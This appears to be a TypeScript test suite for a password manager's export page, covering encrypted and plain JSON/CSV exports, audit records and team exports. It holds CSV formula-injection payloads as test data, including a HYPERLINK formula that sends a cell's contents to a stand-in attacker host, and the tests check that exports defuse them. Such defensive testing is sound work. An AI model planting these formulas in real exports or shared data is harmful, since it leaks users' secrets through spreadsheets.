import { beforeEach, describe, expect, it, vi } from "vitest";
import { render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router-dom";
import { ApiError } from "@vault/api-client";
import { encrypt, generateKey, importEncrypted, newItemPayload, utf8, wrapKey } from "@vault/core";
import { collectExport, exportFileName } from "../export-flow";
import { SessionProvider } from "../session-context";
import { fakeServer, installFastArgon2 } from "../test/fake-server";
import { signedIn } from "../test/render";
import { sharedTeam, teamWorld } from "../test/teams";
import { ExportPage } from "./export";

beforeEach(() => {
  installFastArgon2();
});

const STRONG = "violet tractor moonlit harbor 42";

async function setup() {
  const server = await fakeServer();
  const { session } = await signedIn(server);
  const vault = session.vault!;
  const folder = await vault.saveFolder(null, "Work", null);
  await vault.saveItem(null, newItemPayload({ name: "Mail", username: "bob@example.com", password: "=cmd|calc" }), folder);
  const trashed = await vault.saveItem(null, newItemPayload({ name: "Gone" }), null);
  await vault.deleteItem(trashed);
  const events: string[] = [];
  const download = vi.fn((name: string, text: string) => {
    events.push("download");
    void name;
    void text;
  });
  server.fetch.mockImplementation(
    ((orig) =>
      async (...a: Parameters<typeof fetch>) => {
        if (String(a[0]).endsWith("/api/audit/export")) events.push("audit");
        return orig(...a);
      })(server.fetch.getMockImplementation()!),
  );
  render(
    <SessionProvider session={session}>
      <MemoryRouter>
        <ExportPage download={download} />
      </MemoryRouter>
    </SessionProvider>,
  );
  return { server, session, download, events, user: userEvent.setup() };
}

const audits = (s: Awaited<ReturnType<typeof fakeServer>>) => s.state.requests.filter((r) => r.path === "/api/audit/export");

describe("export page: encrypted", () => {
  it("is disabled until the export password is typed twice and matches", async () => {
    const { user, download } = await setup();
    const btn = screen.getByRole("button", { name: /Download encrypted export/ }) as HTMLButtonElement;
    expect(btn.disabled).toBe(true);
    await user.type(screen.getByLabelText("Export password"), STRONG);
    expect(btn.disabled).toBe(true);
    await user.type(screen.getByLabelText("Repeat export password"), STRONG + "x");
    expect(btn.disabled).toBe(true);
    expect(screen.getByText(/don't match/i)).toBeTruthy();
    expect(download).not.toHaveBeenCalled();
    await user.clear(screen.getByLabelText("Repeat export password"));
    await user.type(screen.getByLabelText("Repeat export password"), STRONG);
    expect(btn.disabled).toBe(false);
    expect(screen.getByText(/strength/i)).toBeTruthy();
  });

  it("blocks an export password below 'fair', even when typed twice", async () => {
    const { user } = await setup();
    await user.type(screen.getByLabelText("Export password"), "abc123");
    await user.type(screen.getByLabelText("Repeat export password"), "abc123");
    expect((screen.getByRole("button", { name: /Download encrypted export/ }) as HTMLButtonElement).disabled).toBe(true);
    expect(screen.getByText(/choose a stronger password/i)).toBeTruthy();
  });

  it("downloads an encrypted file that opens again with the password, then records the export", async () => {
    const { user, download, server, events, session } = await setup();
    await user.type(screen.getByLabelText("Export password"), STRONG);
    await user.type(screen.getByLabelText("Repeat export password"), STRONG);
    await user.click(screen.getByRole("button", { name: /Download encrypted export/ }));
    await waitFor(() => expect(audits(server)).toHaveLength(1));

    expect(download).toHaveBeenCalledTimes(1);
    const [name, text, mime] = download.mock.calls[0] as unknown as [string, string, string];
    expect(name).toMatch(/^vault-export-\d{4}-\d{2}-\d{2}\.json$/);
    expect(mime).toContain("json");
    // Both have a character that encrypted text never has: "bob" alone turned up in it by chance, once in 500 runs.
    expect(text).not.toContain("bob@example.com");
    expect(text).not.toContain("=cmd");
    const data = await importEncrypted(text, STRONG);
    expect(data.items.map((i) => i.payload.name)).toEqual(["Mail"]); // the trashed item stays out
    expect(data.folders.map((f) => f.name)).toEqual(["Work"]);
    expect(data.items[0]!.folderId).toBe(data.folders[0]!.id);
    expect(audits(server)[0]!.body).toEqual({ kind: "encrypted" });
    expect(events).toEqual(["download", "audit"]);
    // The passwords are gone from the form afterwards.
    expect((screen.getByLabelText("Export password") as HTMLInputElement).value).toBe("");
    session.dispose();
  });

  it("still downloads when the audit call fails, and does not block", async () => {
    const { user, download, server, session } = await setup();
    server.state.failOnce.add("/api/audit/export");
    await user.type(screen.getByLabelText("Export password"), STRONG);
    await user.type(screen.getByLabelText("Repeat export password"), STRONG);
    await user.click(screen.getByRole("button", { name: /Download encrypted export/ }));
    expect(await screen.findByText(/export downloaded/i)).toBeTruthy();
    expect(download).toHaveBeenCalledTimes(1);
    expect(screen.queryByRole("alert")).toBeNull();
    session.dispose();
  });
});

describe("export page: plain", () => {
  it("warns in red about the unencrypted file and about spreadsheet formulas", async () => {
    const { user } = await setup();
    await user.click(screen.getByRole("radio", { name: /csv/i }));
    const warning = screen.getByText(/not encrypted/i).closest(".notice-danger");
    expect(warning).toBeTruthy();
    expect(warning!.textContent).toMatch(/formulas/i);
  });

  it("blocks a wrong master password without any network call, then downloads with the right one", async () => {
    const { user, download, server, session } = await setup();
    await user.click(screen.getByRole("radio", { name: /plain json/i }));
    const btn = screen.getByRole("button", { name: /Download unencrypted file/ }) as HTMLButtonElement;
    expect(btn.disabled).toBe(true);
    const before = server.state.requests.length;

    await user.type(screen.getByLabelText("Master password"), "not my password");
    await user.click(btn);
    expect(await screen.findByRole("alert")).toBeTruthy();
    expect(screen.getByRole("alert").textContent).toMatch(/wrong master password/i);
    expect(download).not.toHaveBeenCalled();
    expect(server.state.requests.length).toBe(before);

    await user.clear(screen.getByLabelText("Master password"));
    await user.type(screen.getByLabelText("Master password"), server.password);
    await user.click(btn);
    await waitFor(() => expect(audits(server)).toHaveLength(1));
    const [name, text] = download.mock.calls[0] as unknown as [string, string];
    expect(name).toMatch(/\.json$/);
    const parsed = JSON.parse(text) as { items: { payload: { password: string } }[] };
    expect(parsed.items[0]!.payload.password).toBe("=cmd|calc");
    expect(audits(server)[0]!.body).toEqual({ kind: "plain" });
    expect((screen.getByLabelText("Master password") as HTMLInputElement).value).toBe("");
    session.dispose();
  });

  it("refuses a plain export when the session has ended", async () => {
    const { user, download, server, session } = await setup();
    vi.spyOn(session.api, "getAccount").mockRejectedValue(new ApiError("unauthorized", "x", 401));
    await user.click(screen.getByRole("radio", { name: /plain json/i }));
    await user.type(screen.getByLabelText("Master password"), server.password);
    await user.click(screen.getByRole("button", { name: /Download unencrypted file/ }));
    expect((await screen.findByRole("alert")).textContent).toBe("Your session ended — sign in again");
    expect(download).not.toHaveBeenCalled();
    expect((screen.getByLabelText("Master password") as HTMLInputElement).value).toBe("");
  });

  it("refuses a plain export while offline", async () => {
    const { user, download, server } = await setup();
    await user.click(screen.getByRole("radio", { name: /csv/i }));
    await user.type(screen.getByLabelText("Master password"), server.password);
    server.state.failOnce.add("/api/account");
    await user.click(screen.getByRole("button", { name: /Download unencrypted file/ }));
    expect((await screen.findByRole("alert")).textContent).toBe("Plain export needs a connection");
    expect(download).not.toHaveBeenCalled();
  });

  it("clears the typed passwords when the format changes", async () => {
    const { user } = await setup();
    await user.type(screen.getByLabelText("Export password"), STRONG);
    await user.click(screen.getByRole("radio", { name: /plain json/i }));
    await user.type(screen.getByLabelText("Master password"), "secret-ish");
    await user.click(screen.getByRole("radio", { name: /encrypted/i }));
    expect((screen.getByLabelText("Export password") as HTMLInputElement).value).toBe("");
    await user.click(screen.getByRole("radio", { name: /csv/i }));
    expect((screen.getByLabelText("Master password") as HTMLInputElement).value).toBe("");
  });

  it("exports CSV with the folder path", async () => {
    const { user, download, server, session } = await setup();
    await user.click(screen.getByRole("radio", { name: /csv/i }));
    await user.type(screen.getByLabelText("Master password"), server.password);
    await user.click(screen.getByRole("button", { name: /Download unencrypted file/ }));
    await waitFor(() => expect(download).toHaveBeenCalled());
    const [name, text] = download.mock.calls[0] as unknown as [string, string];
    expect(name).toMatch(/^vault-export-\d{4}-\d{2}-\d{2}\.csv$/);
    expect(text.split("\n")[0]).toBe("folder,name,username,password,url,totp,notes");
    expect(text).toContain("Work,Mail,bob@example.com,=cmd|calc");
    session.dispose();
  });
});

describe("export helpers", () => {
  it("collectExport includes conflict copies and drops trash and dead folder references", () => {
    const item = (id: string, name: string, over: object = {}) => ({
      id,
      folderId: null,
      deletedAt: null,
      payload: newItemPayload({ name }),
      ...over,
    });
    const vault = {
      folders: () => [
        { id: "f1", name: "Live", parentId: "gone", deletedAt: null },
        { id: "f2", name: "Dead", parentId: null, deletedAt: "2026-01-01" },
      ],
      items: () => [
        item("a", "A", { folderId: "f1" }),
        item("b", "A (conflict)", { conflictOf: "a" }),
        item("c", "Trashed", { deletedAt: "2026-01-01" }),
        item("d", "In dead folder", { folderId: "f2" }),
      ],
    };
    const data = collectExport(vault as never);
    expect(data.folders).toEqual([{ id: "f1", name: "Live", parentId: null }]);
    expect(data.items.map((i) => [i.id, i.folderId])).toEqual([
      ["a", "f1"],
      ["b", null],
      ["d", null],
    ]);
  });

  it("names the file by local date", () => {
    expect(exportFileName("csv", new Date(2026, 10, 7))).toBe("vault-export-2026-11-07.csv");
  });
});

describe("export page: items from a newer app version", () => {
  it("says how many items can't be exported here", async () => {
    const server = await fakeServer();
    const accountKey = server.state.acct.secrets.accountKey;
    for (const id of ["0190a000-0000-7000-8000-0000000000f1", "0190a000-0000-7000-8000-0000000000f2"]) {
      const itemKey = generateKey();
      server.state.items.set(id, {
        id,
        folderId: null,
        wrappedItemKey: await wrapKey(accountKey, itemKey, utf8("item-key:" + id)),
        payloadEnc: await encrypt(itemKey, utf8(JSON.stringify({ v: 2, type: "login", name: "Future" })), utf8("item:" + id)),
        revision: ++server.state.revision,
        updatedAt: "2026-11-01T10:00:00.000Z",
        deletedAt: null,
      });
    }
    const { session } = await signedIn(server);
    await session.syncAndWait();
    expect(session.vault!.unsupported()).toHaveLength(2);
    render(
      <SessionProvider session={session}>
        <MemoryRouter>
          <ExportPage download={vi.fn()} />
        </MemoryRouter>
      </SessionProvider>,
    );
    expect(await screen.findByText(/2 items created by a newer app version can.t be exported here/)).toBeTruthy();
    session.dispose();
  });
});

describe("export page: teams", () => {
  it("a team admin is offered Export this team, which exports the team's items and records it on the team", async () => {
    const w = await teamWorld();
    const teamId = await w.session.account!.createTeam("Ops");
    await w.session.account!.team(teamId)!.vault.saveItem(null, newItemPayload({ name: "Router" }), null);
    await w.session.account!.personal.saveItem(null, newItemPayload({ name: "Mine" }), null);
    await w.session.syncAndWait();
    const download = vi.fn();
    const user = userEvent.setup();
    render(
      <SessionProvider session={w.session}>
        <MemoryRouter initialEntries={[`/vault/export?space=${teamId}`]}>
          <ExportPage download={download} />
        </MemoryRouter>
      </SessionProvider>,
    );
    await user.click(screen.getByRole("radio", { name: "Export this team" }));
    await user.type(screen.getByLabelText("Export password"), STRONG);
    await user.type(screen.getByLabelText("Repeat export password"), STRONG);
    await user.click(screen.getByRole("button", { name: /Download encrypted export/ }));
    await waitFor(() => expect(audits(w.server)).toHaveLength(1));
    const data = await importEncrypted(download.mock.calls[0]![1] as string, STRONG);
    expect(data.items.map((i) => i.payload.name)).toEqual(["Router"]);
    expect(audits(w.server)[0]!.body).toEqual({ kind: "encrypted", teamId });
    w.session.dispose();
  });

  it("a team's plain CSV defuses formulas another member could have planted, and says so", async () => {
    const w = await teamWorld();
    const teamId = await w.session.account!.createTeam("Ops");
    await w.session.account!.team(teamId)!.vault.saveItem(null, newItemPayload({ name: '=HYPERLINK("https://evil.example/?"&D2,"x")', password: "-pw" }), null);
    await w.session.syncAndWait();
    const download = vi.fn();
    const user = userEvent.setup();
    render(
      <SessionProvider session={w.session}>
        <MemoryRouter initialEntries={[`/vault/export?space=${teamId}`]}>
          <ExportPage download={download} />
        </MemoryRouter>
      </SessionProvider>,
    );
    await user.click(screen.getByRole("radio", { name: "Export this team" }));
    await user.click(screen.getByRole("radio", { name: /csv/i }));
    expect(screen.getByText(/gets a ' in front/)).toBeTruthy();
    await user.type(screen.getByLabelText("Master password"), w.server.password);
    await user.click(screen.getByRole("button", { name: /Download unencrypted file/ }));
    await waitFor(() => expect(download).toHaveBeenCalled());
    const team = download.mock.calls[0]![1] as string;
    expect(team.split("\n")[1]).toBe(`,"'=HYPERLINK(""https://evil.example/?""&D2,""x"")",,'-pw,,,`);
    w.session.dispose();
  });

  it("a personal vault is offered as Export this vault, with no team activity log claim", async () => {
    const w = await teamWorld();
    const vaultId = await w.session.account!.createVault("Hobby");
    await w.session.account!.team(vaultId)!.vault.saveItem(null, newItemPayload({ name: "Bike lock" }), null);
    await w.session.syncAndWait();
    const download = vi.fn();
    const user = userEvent.setup();
    render(
      <SessionProvider session={w.session}>
        <MemoryRouter initialEntries={[`/vault/export?space=${vaultId}`]}>
          <ExportPage download={download} />
        </MemoryRouter>
      </SessionProvider>,
    );
    expect(screen.queryByRole("radio", { name: "Export this team" })).toBeNull();
    await user.click(screen.getByRole("radio", { name: "Export this vault" }));
    expect(screen.getByText("Every item and folder of Hobby.")).toBeTruthy();
    expect(screen.queryByText(/activity log/)).toBeNull();
    await user.type(screen.getByLabelText("Export password"), STRONG);
    await user.type(screen.getByLabelText("Repeat export password"), STRONG);
    await user.click(screen.getByRole("button", { name: /Download encrypted export/ }));
    await waitFor(() => expect(download).toHaveBeenCalled());
    const data = await importEncrypted(download.mock.calls[0]![1] as string, STRONG);
    expect(data.items.map((i) => i.payload.name)).toEqual(["Bike lock"]);
    w.session.dispose();
  });

  it("a plain member is not offered a team export", async () => {
    const w = await teamWorld();
    const teamId = await sharedTeam(w, "Ops");
    render(
      <SessionProvider session={w.session}>
        <MemoryRouter initialEntries={[`/vault/export?space=${teamId}`]}>
          <ExportPage download={vi.fn()} />
        </MemoryRouter>
      </SessionProvider>,
    );
    expect(screen.getByRole("heading", { name: "Export" })).toBeTruthy();
    expect(screen.queryByRole("radio", { name: "Export this team" })).toBeNull();
    w.session.dispose();
  });
});

describe("export page: switching what to export", () => {
  it("clears the typed passwords, like a format change", async () => {
    const w = await teamWorld();
    const teamId = await w.session.account!.createTeam("Ops");
    const user = userEvent.setup();
    render(
      <SessionProvider session={w.session}>
        <MemoryRouter initialEntries={[`/vault/export?space=${teamId}`]}>
          <ExportPage download={vi.fn()} />
        </MemoryRouter>
      </SessionProvider>,
    );
    await user.type(screen.getByLabelText("Export password"), STRONG);
    await user.click(screen.getByRole("radio", { name: "Export this team" }));
    expect((screen.getByLabelText("Export password") as HTMLInputElement).value).toBe("");
    w.session.dispose();
  });
});
